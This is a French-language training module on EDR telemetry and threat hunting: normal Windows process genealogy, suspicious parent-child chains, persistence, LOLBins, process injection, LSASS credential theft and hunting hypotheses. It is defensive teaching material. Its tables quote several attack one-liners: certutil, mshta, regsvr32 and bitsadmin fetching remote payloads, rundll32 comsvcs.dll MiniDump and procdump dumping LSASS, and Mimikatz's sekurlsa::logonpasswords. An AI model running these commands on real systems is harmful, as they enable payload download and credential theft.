La plupart des attaques finissent par **exécuter quelque chose sur un poste ou un serveur** : un script, un outil de vol d'identifiants, un implant. L'EDR (*Endpoint Detection and Response*) observe ces actions en continu et permet d'y répondre à distance. Ce module t'apprend à lire ce que voit un EDR (arbres de processus, persistance, binaires détournés, accès à la mémoire) et à aller chercher les attaquants **avant** qu'une alerte ne se déclenche : la chasse aux menaces.

> [!IMPORTANT]
> Sur un poste, la question n'est pas « ce programme est-il malveillant ? » mais « **ce comportement est-il normal ici** ? ». PowerShell, rundll32 ou certutil sont légitimes ; Word qui lance PowerShell caché, rundll32 qui lit la mémoire de LSASS ou certutil qui télécharge un exécutable ne le sont pas.

## Ce que voit un EDR

| Télémétrie | Exemples | Équivalent Sysmon |
|---|---|---|
| Processus | création, ligne de commande, parent, hash, signature | 1 |
| Réseau | connexions par processus, requêtes DNS | 3, 22 |
| Fichiers | création, modification, suppression | 11, 23 |
| Registre | clés créées ou modifiées | 12, 13 |
| Mémoire | accès à un autre processus, injection | 8, 10 |

Et ce qu'il permet de **faire** : isoler le poste du réseau (en gardant le lien avec la console), tuer un processus, mettre un fichier en quarantaine, collecter des artefacts ou ouvrir une session de réponse à distance (*live response*). Les principaux EDR : Microsoft Defender for Endpoint, CrowdStrike Falcon, SentinelOne, Cortex XDR, et HarfangLab (éditeur français certifié par l'ANSSI).

## Lire un arbre de processus

Un Windows sain a une généalogie très stable. La connaître permet de repérer immédiatement un imposteur.

```mermaid
flowchart TB
    A["smss.exe"] --> B["wininit.exe"]
    A --> C["winlogon.exe"]
    B --> D["services.exe"]
    B --> E["lsass.exe"]
    D --> F["svchost.exe"]
    C --> G["userinit.exe"]
    G --> H["explorer.exe"]
    H --> I["applications de l'utilisateur<br/>winword.exe, chrome.exe…"]
```

| Processus | Parent attendu | Emplacement attendu | Signe d'imposture |
|---|---|---|---|
| `svchost.exe` | `services.exe` | `C:\Windows\System32` | autre parent, autre dossier, nom approchant (`scvhost.exe`) |
| `lsass.exe` | `wininit.exe` | `C:\Windows\System32` | plus d'une instance, autre parent |
| `explorer.exe` | `userinit.exe` (qui se termine ensuite) | `C:\Windows` | lancé depuis `%TEMP%` ou `C:\Users\Public` |

Les **chaînes suspectes** à connaître par cœur :

| Chaîne | Ce qu'elle évoque |
|---|---|
| `winword.exe` ou `excel.exe` → `cmd.exe` / `powershell.exe` | document piégé |
| `outlook.exe` → `mshta.exe` / `wscript.exe` | pièce jointe de script |
| `w3wp.exe` (IIS) → `cmd.exe` | webshell sur un serveur web |
| `explorer.exe` → `powershell.exe -w hidden -enc …` | raccourci LNK piégé |
| `wmiprvse.exe` → `powershell.exe` | exécution à distance par WMI (déplacement latéral) |
| `services.exe` → binaire au nom aléatoire | service créé par PsExec ou un outil d'attaque |

## La persistance

Pour survivre à un redémarrage, l'attaquant doit laisser quelque chose qui se relance tout seul.

| Mécanisme | Où | Traces | ATT&CK |
|---|---|---|---|
| **Clés Run** | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` (et `HKLM`) | Sysmon 13 | T1547.001 |
| **Dossier Démarrage** | `…\Start Menu\Programs\Startup` | Sysmon 11 | T1547.001 |
| **Tâche planifiée** | `schtasks /create …` | 4698, journal du planificateur (106) | T1053.005 |
| **Service** | `sc create …` | 4697, 7045 | T1543.003 |
| **Abonnement WMI** | filtre + consommateur + liaison dans le dépôt WMI | Sysmon 19, 20, 21 | T1546.003 |

L'abonnement WMI est le plus discret : rien dans les clés Run ni dans les tâches, tout vit dans le dépôt WMI. L'outil **Autoruns** (Sysinternals) liste tous ces emplacements d'un coup, onglet WMI compris.

> [!TIP]
> Pour la persistance, l'**analyse de fréquence** est redoutable : sur un parc de 2 000 postes, une tâche planifiée présente partout est probablement légitime ; une tâche présente sur un seul poste, lancée depuis `C:\Users\Public`, mérite un regard.

## Les LOLBins

Les **LOLBins** (*Living Off the Land Binaries*) sont des programmes légitimes, signés par Microsoft, que les attaquants détournent pour télécharger, exécuter ou contourner des contrôles. Le projet **LOLBAS** les recense.

| Binaire | Usage légitime | Détournement | Exemple |
|---|---|---|---|
| `certutil.exe` | gérer les certificats | télécharger, décoder du Base64 | `certutil -urlcache -split -f http://…/a.txt a.exe` |
| `mshta.exe` | exécuter des applications HTA | exécuter un script distant | `mshta http://…/page.hta` |
| `rundll32.exe` | appeler une fonction de DLL | exécuter une DLL malveillante, dumper LSASS | `rundll32 comsvcs.dll, MiniDump <PID> l.dmp full` |
| `regsvr32.exe` | enregistrer une DLL | exécuter un script distant (*Squiblydoo*) | `regsvr32 /s /n /u /i:http://…/x.sct scrobj.dll` |
| `bitsadmin.exe` | transferts en arrière-plan | télécharger discrètement | `bitsadmin /transfer j http://…/a.exe C:\…\a.exe` |

Une détection efficace combine le binaire, ses **arguments** et son **contexte** : `certutil` qui télécharge un `.exe` depuis une adresse IP brute n'a rien d'une opération de certificat.

## L'injection de processus

Pour se cacher et hériter des droits d'un processus légitime, un malware **injecte son code** dans un autre processus : injection de DLL, thread distant (`CreateRemoteThread`), *process hollowing* (un processus légitime démarré suspendu, dont le code est remplacé).

Les indices :

- **Sysmon 8** : un processus crée un thread dans un autre ;
- un processus qui fait soudain quelque chose d'étranger à sa fonction : `notepad.exe` qui se connecte à Internet, `rundll32.exe` **sans argument** qui communique ;
- des régions mémoire **exécutables sans fichier associé**, que l'EDR ou Volatility (module Forensique) savent repérer.

## Le vol d'identifiants dans LSASS

`lsass.exe` gère l'authentification et garde en mémoire des secrets (empreintes NT, tickets Kerberos). Le lire, c'est récupérer de quoi se déplacer dans tout le domaine (pass-the-hash, pass-the-ticket).

| Méthode | Trace |
|---|---|
| Mimikatz (`sekurlsa::logonpasswords`) | Sysmon 10 : accès à `lsass.exe`, droits de lecture mémoire |
| `procdump -ma lsass.exe` | outil Sysinternals légitime, fichier `.dmp` créé |
| `rundll32 comsvcs.dll, MiniDump` | LOLBin, fichier `.dmp` créé (Sysmon 11) |
| Gestionnaire des tâches, « créer un fichier de vidage » | accès interactif, `lsass.DMP` dans `%TEMP%` |

```text
Sysmon – Event ID 10 – Process Access
  SourceImage:   C:\Users\Public\update.exe
  TargetImage:   C:\Windows\System32\lsass.exe
  GrantedAccess: 0x1010
```

Les protections, de la plus efficace à la plus simple : **Credential Guard** (les secrets sont isolés par virtualisation, LSASS n'en garde plus de version exploitable), la **protection LSA** (`RunAsPPL`, LSASS devient un processus protégé), la **règle ASR** « bloquer le vol d'informations d'identification à partir de LSASS », et la règle du tiering : jamais de session d'administrateur du domaine sur un poste de travail.

## La chasse aux menaces (threat hunting)

Les règles de détection ne voient que ce qu'on a prévu. La **chasse** part du principe qu'un attaquant est peut-être déjà là, sans alerte, et va le chercher activement.

```mermaid
flowchart LR
    A["Hypothèse<br/>(CTI, ATT&CK,<br/>incident passé)"] --> B["Données<br/>nécessaires"]
    B --> C["Requêtes<br/>et analyse"]
    C --> D{"Résultat"}
    D -->|"attaque trouvée"| E["Incident"]
    D -->|"rien trouvé"| F["Nouvelle règle<br/>de détection"]
    D -->|"données manquantes"| G["Amélioration<br/>de la visibilité"]
    F --> A
```

Une bonne hypothèse est **précise et testable** :

| Mauvaise hypothèse | Bonne hypothèse |
|---|---|
| « il y a peut-être des attaquants dans le réseau » | « un attaquant persiste via des tâches planifiées qui lancent PowerShell depuis un dossier utilisateur » |
| « chercher tout ce qui est suspect » | « un outil de vol d'identifiants a accédé à la mémoire de LSASS sur un serveur ce mois-ci » |

> [!EXAMPLE]
> Hypothèse : persistance par tâche planifiée (T1053.005). Données : événements 4698 et Sysmon 1 où le parent est `svchost.exe` (service Planificateur). Requête : lister les commandes lancées par des tâches, regroupées par ligne de commande, et trier par **nombre de postes** croissant. Résultat : 41 commandes présentes sur tout le parc (logiciels connus) et une seule, sur deux postes, qui lance `powershell -w hidden` depuis `C:\Users\Public\`. Incident ouvert, et une règle de détection écrite pour la suite.

Même une chasse qui ne trouve rien est utile : elle laisse une règle de détection, ou révèle qu'une source de données manque.

> [!TIP]
> Le lab [Arbre de processus d'un poste infecté](/labs/lab-edr-tree) reprend tout ce module sur un cas concret : vecteur d'entrée, implant, persistance et vol d'identifiants dans LSASS.

## À retenir

- L'EDR observe processus, réseau, fichiers, registre et mémoire, et permet d'**isoler**, tuer, mettre en quarantaine.
- Généalogie normale : `services.exe` → `svchost.exe`, `wininit.exe` → `lsass.exe`. Un autre parent ou un autre dossier est suspect.
- Chaînes suspectes : Office → PowerShell, `w3wp.exe` → `cmd.exe`, `wmiprvse.exe` → PowerShell.
- Persistance : clés **Run**, dossier Démarrage, **tâches planifiées**, **services**, abonnements **WMI** ; Autoruns et l'analyse de fréquence pour les trouver.
- **LOLBins** : certutil, mshta, rundll32, regsvr32, bitsadmin ; on juge les arguments et le contexte.
- Injection : Sysmon 8, mémoire exécutable sans fichier, processus au comportement étranger à sa fonction.
- LSASS : Sysmon 10 vers `lsass.exe`, fichiers `.dmp` ; protections **Credential Guard**, RunAsPPL, règle ASR.
- Chasse : une hypothèse précise, des données, des requêtes ; résultat = incident, nouvelle règle ou manque de visibilité.
